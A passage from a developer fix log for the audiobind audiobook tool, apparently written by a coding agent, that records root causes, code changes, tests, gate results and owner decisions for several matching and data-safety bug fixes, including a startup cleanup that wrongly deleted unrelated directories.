and probe test files gave `Ran 141 tests`, `OK`. Those files are `test_encode_correctness`,
`test_fix_b2_unreadable_total`, `test_mixed_codec_concat`, `test_output_format`, `test_pcm_scratch`,
`test_duration_like_for_like`, `test_ffmpeg_hardening`, `test_probe_audio_stream` and
`test_probe_exit_status`.

Preflight (`/opt/data/briefs/tools/wq_2026-12-27-core-11_preflight.py`):
- `ruff check --statistics` matches the base exactly: 1045 E501, 26 I001, 19 F401, 16 B905,
  4 F541, and so on, 1136 in total on both sides;
- no added line is over 110 characters;
- the only non-E501 findings in the touched files are 6 B905s that were already there;
- `docs/verify-page.py` ends `FAILURES: none`.

The match bench was not run, because no matching, tiering or unit-selection code changed.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-11_gate.py 06a0434`, an isolated
`git archive` copy of the commit; logs in `/opt/data/briefs/gates/wq-2026-12-27-core-11-06a0434/`):

```
gate for 06a0434 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-11-06a0434/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5247 tests in 1207.434s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

**For the owner** (not a decision this fix needs, just behaviour to know about):
- An output whose audio stream gives no duration is now read packet by packet. On a long book this
  adds seconds to about a minute of verification. Real AAC-in-MP4 and Xing-tagged MP3 outputs give
  a stream duration, so this should be rare.
- An output that cannot be measured at all now fails instead of publishing. If one ever shows up
  on Tower, the failure says so in plain words ("could not be measured"); it does not say "dropped".

## 2026-12-27-core-10 — MED BUG — A completed download can show "waiting" for ever after conversion fails

Target `pass/wq-2026-12-27-core-10` in `/opt/data/wt-wq-2026-12-27-core-10`, base `d62d729`.
Fix commit `c48bc15`. Source `review-2026-12-27-core-e52eb13.md`. The cited code resolves at the
base. `watcher._download_verdict` loops `for word in ("held", "review")` and otherwise returns
`("", None)`. `prefetch.DECIDED` includes `"failed"`, so no ordinary scan retries a failed unit.

**Root cause.** Take a downloaded row whose own unit (`ingest:<download_name>`) failed to convert.
The verdict was `""`, so `resolve_library` left the row exactly as it was. The row kept saying
`downloaded - waiting for the converted book`, gave no reason and offered no way to the book. The base
test `test_a_unit_in_any_other_state_leaves_the_row_exactly_as_it_is` locked that in for `failed`.

**What changed.**
- `audiobind/watcher.py`: adds `FAILED_NOTE = "conversion failed - open the book to try again"` and
  `DECISION_NOTES` (held, review, failed, in the order they win). `_download_verdict` now reports
  `("failed", unit)` after held and review. `resolve_library` writes the first line, the unit's own
  note (the reason) and the unit's key. This happens only through step 2, the units the download
  itself became. A failed unit found by ASIN or by title (steps 3 and 5) is not used, because it
  may be an older copy of the same book that the download is meant to replace. Once the named unit
  no longer says held, review or failed (for example the owner retried it and it is pending or
  converting), the row goes back to `DOWNLOADED_NOTE`.
- `audiobind/state.py`: adds the wishlist column `note_unit` (`TEXT NOT NULL DEFAULT ''`) through
  the existing additive migration list, and returns it on the row dict. `wishlist_set_note(...,
  unit="")` stores it together with the note. It still writes nothing when both are unchanged.
- `audiobind/web.py` (`_wishlist_row_html`): a `downloaded` row whose first note line is
  `FAILED_NOTE` and which has a `note_unit` is marked `ab-wl-bad`. It also gets a link,
  `<a class="ab-wl-open" href="/?book=<unit key>">Open the book to try again</a>`. `/?book=` is the
  same link the Series page uses, and it opens that book's window, which has **Check match** and
  **Convert**.
- `docs/using.md`: a paragraph in the Wishlist section about downloaded rows.

**Tests** (`tests/test_wishlist_held.py`, new class `TestFailedUnit`, 6 tests). `failed` is dropped
from the "any other state" subtest list.
- a failed download unit puts its reason and `note_unit` on the row, and a second pass writes nothing;
- the row renders the reason and the `/?book=ingest%3A...` link, HTML-escaped;
- a held sibling in the same multi-book download wins over a failed one;
- once retried (the unit is `pending`), the note goes back to `DOWNLOADED_NOTE`, the unit is cleared
  and there is no link; when the unit converts, the row leaves the wishlist;
- a failed unit found only by ASIN or title leaves the row byte-identical;
- a `FAILED_NOTE` note with no unit gets no link.

Before the fix, the new file run against a `git archive HEAD` copy gave `Ran 38 tests`,
`FAILED (errors=5)`: the five new behaviour tests failed, and the ASIN/title guard passed as
intended. After the fix, the preflight ran `test_wishlist_held`, `test_wishlist_tab` and the
doc-reading tests `test_book_tabs_doc` and `test_csrf`: `Ran 70 tests`, `OK`. In the same
preflight, `docs/verify-page.py` ended `FAILURES: none` and no added line was over 110 characters.
`python3 -m unittest tests.test_wishlist_held tests.test_wishlist_tab tests.test_watcher`
gave `Ran 106 tests`, `OK`.

The match bench was not run, because no matching, tiering or unit-selection code changed. Only the
wishlist note pairing in `watcher.resolve_library` changed.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-10_gate.py c48bc15`, an isolated
`git archive` copy of the commit; logs in `/opt/data/briefs/gates/wq-2026-12-27-core-10-c48bc15/`):

```
gate for c48bc15 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-10-c48bc15/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5238 tests in 1273.712s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

**Needs decision (owner).**
- The link opens the book's window, not a one-click retry. A failed book there offers **Check match**
  (re-audit and convert if it passes) and **Convert** (force). Neither is pressed for you, and which
  one is right depends on why the book failed. A direct "Retry" button on the wishlist row would post
  `/api/unit` from another page. I left that out; say if you want it.
- Rows that are already stuck on a live install recover on the next `resolve_library` pass without a
  migration step: the column is added empty, and the failed verdict writes it. Rows already held or
  in review get their `note_unit` on that same pass (one note-only write, with the text unchanged).
  So the reset to "waiting" now also applies to them once the owner decides and the unit starts
  converting. Before, those notes stayed until the book converted. This is a small change in
  behaviour beyond the finding, and the same rule as for failed.

# FIXES — pass/wq-2026-12-30-matching-4

## 2026-12-30-matching-4 — HIGH MATCH — A single installment can pass as the complete audiobook

Target `pass/wq-2026-12-30-matching-4` in `/opt/data/wt-wq-2026-12-30-matching-4`, base `96a3e3e`.
Fix commit `261efd6`. Source `review-2026-12-30-matching-b492a03.md`. The cited code resolves at
the base: `matching.catalog_titles` runs `for v in (t, strip_brackets(t)):` and `series._PART_TITLE_RE`
starts with `r"\b\d+\s+of\s+\d+\b"`.

**Root cause.** The series shelf (`series.is_part_title`) lists "The Kingdom (1 of 3)" as a part.
The matcher never read that marker. `strip_brackets` drops the `(1 of 3)` group before scoring, so
the part scored title 1.00 against a folder naming the whole book. With agreeing author and runtime
it graded HIGH and would convert. Reproduced at the base with the new tests: a lone
`Chronicles of the Northern Kingdom (1 of 3)`, or the plain title with subtitle `Part 2 of 4`, gave
`'HIGH' != 'LOW'`. The pipeline run gave the note `'dry run - nothing written'` with no hold.

**What changed.**
- `audiobind/markers.py`: the one installment detector. It has `INSTALLMENT_PATTERN`
  (`\b(\d+)\s+of\s+(\d+)\b`, the shelf's pattern with capture groups), `installments(*texts)`
  returning the `(N, M)` pairs, and `installment_mismatch(wanted, found)`. It is deliberately kept
  out of `_PATTERNS`. `edition_mismatch` is symmetric and `tracker.py` uses it, so a folder that
  names a position such as "Book 3 of 7" must not cast doubt on every whole-book hit.
- `audiobind/series.py`: `_PART_TITLE_RE` is built from `markers.INSTALLMENT_PATTERN`. The
  adaptation alternatives are unchanged, so `is_part_title` gives the same answers.
- `audiobind/matching.py` (`_search_match`): the folder's installments are read from the same
  original words as the edition markers. A candidate whose title or subtitle names an installment
  gets an `edition_conflict` unless the folder names that same installment, and only if no other
  edition marker already conflicts. That reuses the existing path: the part is ranked below a
  whole-book candidate, it is never corroborated into first place, it is graded LOW, and the
  pipeline note ends `- graded LOW, not converted automatically`. The note is "catalog hit is a
  single installment (1 of 3) of the book and your folder names the whole work". When the folder
  names another part it is "catalog hit is installment 1 of 3 and your folder says 2 of 3".
- Docs: a paragraph in `docs/using.md` (matching section), and in `docs/match-testing.md` the E
  `edition` reason now covers the installment.

**Tests.** The new file `tests/test_match_installment.py` has 8 tests:
- parts in `(1 of 3)`, `[2 of 3]` and `, Part 1 of 2` form, plus a dramatized part for a folder
  that names the adaptation, are held at LOW;
- an installment in the subtitle is held;
- the whole book wins over its part in either catalog order;
- a folder naming the same installment is not held, and a folder naming another one is held;
- a whole book stays HIGH;
- `series.is_part_title` and `markers.installments` agree, and ordinary titles are not parts;
- the pipeline note names the installment, and the book goes to `review` without converting.

Before the fix: `Ran 8 tests`, `FAILED (failures=7, errors=12)`. After: with `test_match_gates`
and `test_series_slots`, `Ran 58 tests`, `OK`. The doc-reading tests (`test_book_tabs_doc`,
`test_csrf`, `test_matchbench`) plus those three files: `Ran 136 tests`, `OK`.

**Match bench** (`python3 -m tests.matchbench`, on the fix tree before commit):
```
MATCH BENCH  audiobind 0.26.18-dev2  ·  corpus 123 real rows + 55 adversarial cases  ·  frozen catalog 350 responses (314 used, 0 missing)
D grade safety      wrong@HIGH 0 (known defects 2)   wrong@MEDIUM 0   wrong@LOW/COLL 5   right@HIGH 61   right@MEDIUM 0   right but LOW 38
F decision          would_convert_wrong 0   would_hold_wrong 0   held a wrong pick 0   unverified writes 0   runtime unknown 0   (if AUTO_CONVERT=medium: wrong writes 0)
  adversarial       45/55 meet the spec; known gaps 10 (still failing: 10); wrong@HIGH 1; would_convert_wrong 1 (held a wrong pick 0)
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       431 catalog searches per run (baseline 431), 0 row(s) moved - score-only, never fails the gate
GATE: PASS
```
The adversarial wrong@HIGH is the existing known gap `regional_edition_unreachable_runtime_agrees`,
not something this fix touches. Every `N of M` string in the bench data and the frozen cache is a
dramatized-adaptation part (Red Rising, Golden Son, Light Bringer, Theft of Swords, and in
random200: Warbreaker, Dark Age, Beyond the Shadows, Elantris). None of them is a pick the change
moves.

**Gate** on `261efd6`. Full log: `/opt/data/briefs/gates/wq-2026-12-30-matching-4-261efd6/gate.log`.
```
$ python3 -m unittest discover -s tests -q
Ran 5232 tests in 1212.363s

OK
[exit 0, 1214s]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none
[exit 0, 2s]

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
[exit 0, 0s]
```
Running `ruff check --statistics .` on the branch and on the base `96a3e3e` gives identical
results: 1136 findings each (1045 E501, 26 I001, 19 F401, 16 B905, 4 F541, and so on), with zero
invalid-syntax. No added line is over 110 characters. ruff is off PATH in the sandbox, so it was run
as `/home/hermes/.hermes/home/.local/bin/ruff` by `/tmp/wq-2026-12-30-matching-4_gate.py`.

**Needs decision (owner).**
1. A whole book whose catalog title or subtitle reads "Book 1 of 3" would now be held at LOW for
   a plain folder. The shelf's pattern cannot tell a series position from a split. There is no such
   title in the bench data or the frozen cache. Excluding `Book|Volume N of M` would change what the
   shelf lists as a part too, so that is left to you.
2. The reverse direction is not held by this rule: a folder that names "(1 of 3)" with a
   whole-book pick. The runtime gate normally catches that case (a third of the runtime). Say if
   you want it held explicitly.
3. Word-numbered splits ("Part One", and the known defect "King and Maxwell Part 1", a half of a
   split edition) do not match `N of M` and are unchanged. It is still listed in
   `known_defects.csv` and suggests at LOW → review.
4. Related and not changed: the adversarial known gaps `production_split_dramatization_tie` and
   `volume_vs_book_subtitle` (`_work_title` keeps the `(1 of 2)` group, so a part ties the plain
   edition on margin). The bench still reports both as failing gaps.

## 2026-12-30-matching-2 — HIGH MATCH — A numbered series folder can match the wrong volume at HIGH

Target `pass/wq-2026-12-30-matching-2` in `/opt/data/wt-wq-2026-12-30-matching-2`, base `529d8d4`.
Fix commit `19f4840`. Frozen-cache addition `6518442`. Source `review-2026-12-30-matching-b492a03.md`.
The cited code resolves at the base. `units._guess` runs `title = SEQ_RE.sub("", title)` (now
`units.py:1065`), and `matching.position_conflict` ends with `if not q or not c or q & c: return ""`.

**Root cause.** In `Avery Writer/Realm/02 - The Kingdom` the scanner reads author `Avery Writer`,
series `Realm` and title `The Kingdom`. The `02` is stripped and then lost.
`series_positions` reads only "Book N" style positions and trailing numbers, and the folder name
`02 - The Kingdom` has neither. The folder side therefore had no position, and nothing vetoed a lone
"The Kingdom", Realm #1. With a matching runtime it graded HIGH and converted. Reproduced at the base
with the new test: `('B0SYNR0001', 'HIGH') != ('B0SYNR0001', 'LOW')`.

**What changed.**
- `audiobind/units.py`:
  - New field `BookUnit.series_position_guess`, stored in canonical form (`"02"` -> `"2"`,
    `"02.5"` -> `"2.5"`).
  - `_guess` sets it only when the unit has a series and the layout numbers the book:
    - `Series - NN - Title`: `_SERIES_DASH_SEQ_RE` now captures the number as `seq`.
    - A series folder whose stem starts with the number `SEQ_RE` strips: `Author/Series/NN - Title`,
      `Lee Child/Jack Reacher/20 Make Me`, `Jack Reacher Series/17.5 High Heat`.
  - It is not set for the volume-marker layouts. There the name already carries "Book N", which
    `series_positions` reads.
  - `SEQ_RE`'s own exceptions still hold: `13 Hours`, `1984` and an unnumbered `Realm/The Kingdom`
    give no position.
- `audiobind/matching.py`:
  - `position_conflict` takes `series_guess` and `series_position`. The layout position is added as
    an explicit folder position only when the candidate has a numeric catalog sequence **and**
    `_sequence_series_is` confirms that sequence numbers the folder's series.
  - `_sequence_series_is` is new. It uses `_series_words` / `_same_series`, the rule
    `series_conflict` already uses. The check matters because the sequence belongs to
    `series[0]`. A number in some other series, or no sequence at all, vetoes nothing.
  - The veto is the existing one: ranked below candidates that are not vetoed, never corroborated
    into first place, graded LOW, and the note names both book numbers.
- `docs/using.md`, matching section: a paragraph on numbered books in series folders.

**Tests** (`tests/test_match_m1b.py`, `TestMatching01SeriesPosition`):
- `test_numbered_folder_in_a_series_folder_is_that_volume`:
  - the defect, in both layouts: LOW, and the veto names Book 1 and Book 2;
  - the right volume stays HIGH;
  - the right volume wins over the wrong one.
- `test_numbered_folder_position_is_only_compared_within_the_folder_series` is a guard and passes
  at the base too. It covers another series' sequence, no sequence, and an unnumbered folder.
- Before the fix: `Ran 11 tests`, `FAILED (failures=1)`. After: `Ran 11 tests`, `OK`. With the fix,
  `test_match*.py` gives `Ran 312 tests`, `OK`, and `test_unit*.py` gives `Ran 65 tests`, `OK`.

**Match bench.**
- The first run on the fix said `GATE: FAIL (3)`. The cause was one lookup missing from the frozen
  cache, `https://api.audnex.us/books/B0FXYGQBXT?region=us`, on the out-of-scope row
  `Jack Reacher Series/17.5 High Heat`.
- The new position vetoes the Jack Reacher volumes in that pool: Books 1, 2, 4, 5, 8, 17 and 31,
  against the folder's 17.5. All of those vetoes are correct. They move an unrelated hit, "Mile High
  Heat" by Sarah Blue, into the corroboration window.
- `python3 -m tests.matchbench refresh` added that one answer (349 -> 350 responses). It is a real
  record, 464 min, consistent with its search listing. It is committed alone as `6518442`, as
  `docs/match-testing.md` asks.
- The bench then gives `GATE: PASS` with `0 decision change(s)`. The row is still NONE -> review.
  `baseline.csv` was not touched and no `accept` was run.

**Gate** for `6518442` on an isolated `git archive` copy
(`python3 -I /opt/data/briefs/tools/wq_2026-12-30-matching-2_gate.py 6518442 529d8d4`). The logs are
in `/opt/data/briefs/gates/wq-2026-12-30-matching-2-6518442/`:

```
preflight: 0 added .py/.md line(s) over 110 chars
$ python3 -m unittest discover -s tests -q
  Ran 5224 tests in 1213.363s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
$ python3 -m tests.matchbench
    baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  GATE: PASS
  (exit 0)
```

Ruff `--statistics` is identical on the base and the head: 1045 E501, 26 I001, 19 F401, 16 B905,
14 UP031, 4 F541, and the same smaller counts. There are no `invalid-syntax` findings.

**Needs decision.**
- **Frozen-cache refresh.** `docs/match-testing.md` calls a refresh "a reviewed act". Commit
  `6518442` adds one Audnex answer and nothing else. Please review it, or drop it and refresh
  yourself. Without it the bench gate fails on a cache miss, not on a decision.
- **Reading order versus catalog order.** A leading folder number is taken as the catalog series
  position. A library numbered in reading order rather than Audible's order, for example a
  chronological Narnia, now has its exact-title matches graded LOW. They wait in Review with
  both numbers named. This errs toward review, never toward a wrong conversion. Loosening it
  (for example ignoring the layout position when the title is exact) is your call.
- **Not widened.** The layout position feeds only the wrong-volume veto. It does not feed
  `_series_promotion`, which still needs an explicit "Book N". It also does not feed the
  local-index `position` in `pipeline._index_evidence`. Both would change what gets published or
  suggested, so I left them for a separate decision.

## 2026-12-30-matching-1 — HIGH MATCH — A download pin can move to a different book and convert at HIGH

Target `pass/wq-2026-12-30-matching-1` in `/opt/data/wt-wq-2026-12-30-matching-1`, base `0b33960`, fix
commit `5387be0`. Source `review-2026-12-30-matching-b492a03.md`. The cited code resolves at the base:
`matching._pin_editions` builds `work_heads = heads | ({_edition_head(pin.title)} - {""})`. Its only
check on the record fetched for the pick is
`if not resolved.product or not runtime_ok(local_hours, resolved.product.hours, tolerance):`. The note
in `provenance.resolved_note` (now at `provenance.py:354`) then says the pick is "the only edition
of this book".

**Root cause.** The only check that the candidate was the same work as the pin was a shared title
head (the part before the first colon or " - "). "The Expanse: Leviathan Wakes" and "The Expanse:
Caliban's War" share the head "the expanse" and the author. If only the second fit the files, the pin
moved to it at HIGH. The record fetched for the pick was checked only for runtime. A record with
another title, author, language, series position or ASIN still replaced the pin.

**What changed** (`audiobind/matching.py`):
- `_other_work(candidate, pin)` returns why the candidate is not another edition of the pin's work,
  or "" when there is evidence that it is. It requires all of these:
  - **Same head.** The candidate's title head equals the pin's. Matching the folder's head alone
    is no longer enough.
  - **Series-name heads.** If the head is a series name that either product lists, the head does
    not name the work. The parts after the head must then share a head of their own.
  - **Title tails.** If both titles go on past the head, the rest must be the same, or one of them
    must only describe an edition (`_EDITION_TAIL_WORDS`: "The Complete Edition", "10th Anniversary
    Edition", "Dramatized", ...).
  - **Series position.** If both list a position in the same catalogue series, the positions are
    equal. Explicit "Book N" numbers in the two titles must not be disjoint.
  - **Box set or summary.** Neither product carries a box-set or summary marker (`markers.SCOPE` /
    `markers.DERIVATIVE`) that the other lacks.
- `_pin_editions`: the pick must pass `same_work`, which is the folder head, the folder author and
  `_other_work` against the pin. The Audnex record from `match_from_asin` is then rechecked before it
  replaces the pin. Each of these keeps the pin and lists the editions as before:
  - the record's ASIN is not the pick's;
  - the record fails `same_work`;
  - `_other_work(record, pick)` finds the record and the search listing disagree;
  - `language_penalized(record.language)` is true;
  - `_cut_down_signal` fires on the record. This also records `edition_abridged`, so the existing
    cut-down hold note appears.
- The abridged-hold dict now lives in a local `hold_cut_down`, so both places share it. Its
  behaviour is unchanged.
- `docs/using.md`, "Discover and the wishlist": the conditions for moving a pin now say "same book,
  not just the same title start". They give the Expanse example and describe the record recheck.

**Tests** (`tests/test_edition_resolve.py`):
- `TestAnotherWorkUnderTheSameHead`:
  - the next book by title alone;
  - the series name as head;
  - another catalogue series position under the same bare title.
- `TestResolvedRecordRechecked`: the record names another work, another author, another language,
  another series position, a summary, or another ASIN.

Fails before, passes after. At the base the 9 new tests give `Ran 26 tests`, `FAILED (failures=9)`.
The first Expanse fixture had a 30 h pin, and the cut-down guard kept that pin anyway. I lowered it
to 15 h so the test reaches the defect. With the fix, `python3 -m unittest
tests.test_edition_resolve tests.test_edition_abridged` gives `Ran 49 tests`, `OK`. The World War Z
positive cases still resolve: unit and full-scan conversion at HIGH, and the 13.95h / 5.98h / 12.15h
note.

**Gate** for `5387be0`, run in the worktree (`python3 /tmp/wq-2026-12-30-matching-1_gate.py`). The
log is `/tmp/wq-2026-12-30-matching-1_gate.log`:

```
===== verify-page  rc=0  2s
$ python3 docs/verify-page.py          (VERIFY_PORT=18099)
FAILURES: none
===== ruff gate  rc=0  0s
$ ruff check --select E9,F63,F7,F82 .
All checks passed!
===== matchbench  rc=0  1s
$ python3 -m tests.matchbench
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       431 catalog searches per run (baseline 431), 0 row(s) moved - score-only, never fails the gate
GATE: PASS
===== full suite  rc=0  1213s
$ python3 -m unittest discover -s tests -q
Ran 5222 tests in 1210.811s

OK
```

verify-page also writes `watcher test (tracker) failed: AssertionError` to stderr after `FAILURES:
none`. It does the same on a `git archive` copy of the base `0b33960`, so this change did not cause
it. Ruff `--statistics` is identical to the base: 1045 E501, 26 I001, 19 F401, 16 B905, 1136 total.
No added line is over 110 characters.

**Needs decision.**
- **Edition-only words.** `_EDITION_TAIL_WORDS` is my choice of the words that may only describe an
  edition. An edition whose title tail names something else is now held for a person. One example
  is a 5.98 h pin "Foo: The Original" with a candidate "Foo: The Movie Tie-In". In that case the
  editions stay listed and **Use this edition** is one click. It is no longer moved automatically.
  Widening the list loosens the guard. That choice is the owner's.
- **Pin title start must agree.** A download pin whose own title head differs from the folder's can
  no longer be moved, even to a candidate that matches the folder exactly. This is the case where
  the wrong book was downloaded. The fix treats that as the owner's call, not as a wrong edition.
- **No note for a failed recheck.** A record that fails the recheck holds the row with the ordinary
  "Is this the right file?" note. It gives no specific reason. Adding one would need a new stored
  `Match` field, so I left it out of this pass.

## 2026-12-29-core-5 — HIGH BUG — Replace approval can overwrite a different file that appeared during encoding

Target `pass/wq-2026-12-29-core-5` in `/opt/data/wt-wq-2026-12-29-core-5`, base `2726c12`, fix commit
`374cf9e`. Source `review-2026-12-29-core-cef7bd6.md`. The cited lines resolve at the base:
`pipeline.py:744-755` takes `existing = _publication_snapshot(out_path)` and sets
`audit.replace_approved = True`. After the encode, `_publish_recorded` takes
`before = _publication_snapshot(folder / primary.name)` and `if audit.replace_approved:` clears
whatever collision that new snapshot shows.

**Root cause.** The approval was a bare boolean. It did not record which files it was given for.
Suppose a file was replaced, rewritten or created at the destination during a long encode. That
file was then backed up to `.bak-<stamp>` and swapped out under the earlier approval. The later
identity checks (`changed while preparing` / `changed during publication`) compare against `before`.
That is the post-encode snapshot, so they could not see the change.

**What changed** (`audiobind/pipeline.py`):
- `Audit.replace_identities`: a new field. When Replace is approved it is filled with
  `{file name: identity}` from the `existing` snapshot: type, inode, size and mtime_ns for the
  m4b, mp3, `cover.jpg` and `metadata.json`. It is keyed by name, because the first snapshot uses
  the unresolved output path and `before` uses the resolved folder.
- In `_publish_recorded`, an approved replace with a standing collision now compares `before` with
  the approved identities. If any destination differs, publication stops before an intent is
  created or a file is touched. A differing destination is one that was replaced, rewritten in
  place, removed or newly created. In that case:
  - `audit.replace_approved` is cleared;
  - nothing is backed up;
  - the note is `Output collision: <name> already exists, but it changed after Replace was
    approved. Review the existing file before approving the replace again.`

  The book returns to review (`rec("review", note=audit.output_collision)`). The note keeps the
  `Output collision: X already exists,` shape, so the Replace button and
  `queue_reconcile._COLLISION_FILE` still get the right file name.
- If nothing changed, the approved replace proceeds exactly as before. If the collision has gone,
  for example because the stranger's file was removed, the book is published with no approval needed.
- `docs/known-issues.md` (Replace and convert section): one paragraph on the binding.

**Tests** (new `tests/test_core5_replace_bound_to_identity.py`). It uses the `PublishCase` harness
from `test_d1_data_safety` and calls `convert_unit(reencode=True, replace=True)`, the way the web
`replace` action does:
- `test_an_unchanged_destination_is_replaced_as_approved` (control: new m4b placed, the stranger's
  bytes in the `.bak-`)
- `test_a_file_swapped_in_during_the_encode_is_not_replaced` (`os.replace` of a new inode)
- `test_a_file_rewritten_in_place_during_the_encode_is_not_replaced`
- `test_a_sidecar_that_appeared_during_the_encode_is_not_approved_with_the_audio`

Fails before, passes after. With HEAD's `pipeline.py` swapped back in temporarily, the new file
gives `Ran 4 tests`, `FAILED (failures=3)`. The three change-during-encode cases fail and the control
passes. With the fix: `python3 -m unittest tests.test_core5_replace_bound_to_identity
tests.test_replace_and_convert` → `Ran 16 tests`, `OK`. The existing source-text tests in
`test_replace_and_convert.py` still hold.

Preflight:
- No added line is over 110 characters.
- `ruff check --statistics` on `pipeline.py` gives 1 E501, the same as at the base.
- `test_docs_links`, `test_runtime_rank`, `test_title_format_token`, `test_d1_data_safety` and
  `test_pipeline_flow`: `Ran 99 tests`, `OK`.

**Gate** for `374cf9e`, on an isolated `git archive` copy
(`python3 -I /opt/data/briefs/tools/wq_2026-12-29-core-5_gate.py 374cf9e`). The logs are in
`/opt/data/briefs/gates/wq-2026-12-29-core-5-374cf9e/`:

```
gate for 374cf9e (isolated copy /opt/data/briefs/gates/wq-2026-12-29-core-5-374cf9e/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5213 tests in 1205.487s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

Matchbench was not run. The change does not touch matching, tiering or unit selection.

**Needs decision.** None. The open question was how strict "changed" should be. It covers any
identity difference, including an mtime-only touch of the approved file. A false refusal costs one
more Replace click; a false approval costs someone's file. If the owner wants a looser binding,
such as ignoring mtime, that is a deliberate relaxation for them to choose.

## 2026-12-29-core-4 — HIGH SECURITY — Startup cleanup recursively deletes unrelated 'attempt-*' directories

Target `pass/wq-2026-12-29-core-4` in `/opt/data/wt-wq-2026-12-29-core-4`, base `85eaadb`, fix commit
`6551715`. Source `review-2026-12-29-core-cef7bd6.md`. The cited lines resolve at the base:
`daemon.py:330-332` calls `encode.reclaim_stale_attempts()` at start-up, `encode.py:902-925` globs
`root.glob("attempt-*")` and `shutil.rmtree`s any ownerless directory older than `_UNOWNED_PARTS_AGE`
(60 s), and `pipeline.py:664-666` names attempts `f"attempt-{uuid.uuid4().hex}"`.

**Root cause.** The reclaimer decided ownership from the directory name alone. A directory without
an owner file was assumed to be a pre-owner-file attempt and deleted recursively. So an unrelated
`attempt-archive` on a shared work mount lost its contents on the first start more than 60 s after
it was last modified. An empty `attempt.owner` file in any `attempt-*` directory counted as proof too.

**What changed** (`audiobind/encode.py` only):
- `_ATTEMPT_NAME`: a candidate must be named exactly `attempt-<32 lowercase hex>`, the name
  `attempt_work_dir` gives an attempt. Anything else under the work root is skipped before any
  open or stat.
- `_attempt_marker(work_dir)`: `b"audiobind attempt <dir name>\n"`. `claim_attempt` writes it into the
  claiming file before taking the flock and renaming the file to `attempt.owner`. So every attempt
  Audiobind creates, including one killed mid-claim, carries a marker that names its own directory.
- `_carries_marker(fd, dir)`: the owner must be a regular file (fstat, opened `O_NOFOLLOW`) whose
  entire content is that directory's marker. A symlink, a directory, an empty file, or a marker
  naming another directory fails.
- `reclaim_stale_attempts`: recursive removal only for a correctly named directory whose
  `attempt.owner` passes `_carries_marker` and is unlocked. The live-lock check is unchanged.
- `_reclaim_unclaimed_attempt`: a directory with no `attempt.owner` (killed inside `claim_attempt`)
  is removed only when all of these hold:
  - it is older than the grace period;
  - it holds nothing, or exactly one `.attempt.owner.<pid>` file that carries its marker and is not
    locked.
  
  Removal is that file's `unlink` plus `rmdir`, never `rmtree`, so it cannot take anyone's data.
- No doc described the reclaimer (`grep -rn reclaim docs/` finds nothing), so no doc change.
  Docstrings are updated.

**Tests** (`tests/test_audit_top5_scratch.py`):
- The `attempt()` helper now uses real 32-hex names and writes the marker.
- The old assertion that an ownerless directory with contents is reclaimed is removed. That case is
  the bug.
- `test_a_claimed_attempt_is_locked_not_just_listed` now uses a valid name. With `attempt-11ve` it
  would pass on the name filter and never reach the lock.
- New tests:
  - `test_an_unrelated_attempt_archive_is_not_deleted` (`attempt-archive`, `attempt-2019`)
  - `test_an_unrelated_dir_with_an_owner_file_is_not_deleted`
  - `test_an_ownerless_dir_with_contents_is_not_deleted`
  - `test_an_unmarked_owner_file_is_not_proof` (empty owner, and a marker naming another directory)
  - `test_an_owner_symlink_or_directory_is_not_proof`
  - `test_a_dir_killed_while_claiming_is_reclaimed_without_recursion` (empty and marked-claiming
    directories are reclaimed; an unmarked claiming file is not)
  - `test_claim_writes_the_marker_for_its_own_directory`
  - `test_the_real_attempt_name_is_a_candidate` (`pipeline.attempt_work_dir()` round-trip)

After the change: `python3 -m unittest tests.test_audit_top5_scratch -v`, `Ran 18 tests`, `OK`.

Fails before, passes after. The edited test file was run against HEAD's `encode.py` in a temp copy
(`/opt/data/briefs/tools/wq_2026-12-29-core-4_failbefore.py HEAD`). The three FAILs are the reported
deletion. The ERRORs come from the new `encode._attempt_marker`, which does not exist at base:

```
FAIL: test_an_ownerless_dir_with_contents_is_not_deleted
FAIL: test_an_unrelated_attempt_archive_is_not_deleted
FAIL: test_an_unrelated_dir_with_an_owner_file_is_not_deleted
ERROR: (7 tests calling encode._attempt_marker)
Ran 18 tests in 0.034s
FAILED (failures=3, errors=7)
```

**Gate** on `6551715` in an isolated `git archive` copy
(`/opt/data/briefs/tools/wq_2026-12-29-core-4_gate.py`). Logs are in
`/opt/data/briefs/gates/wq-2026-12-29-core-4-6551715/`.

```
gate for 6551715 (isolated copy /opt/data/briefs/gates/wq-2026-12-29-core-4-6551715/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5209 tests in 1204.089s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

Preflight on the same sha found no added line over 110 characters. `ruff check --statistics` on the
changed `.py` files gives the same counts at the parent and at the fix (2 E501, 2 B905, 1 I001), so
there is no new drift. Matchbench was not run: matching, tiering and unit selection are untouched.

**Needs decision (owner)**
- **Leftover scratch from before this fix.** Two kinds of directory are now left in place and never
  reclaimed:
  - one created before owner files existed;
  - one hard-killed under v0.26.17–this fix, whose `attempt.owner` was written empty.

  This is the safe choice: the marker is the only proof. The cost is that such scratch stays on the
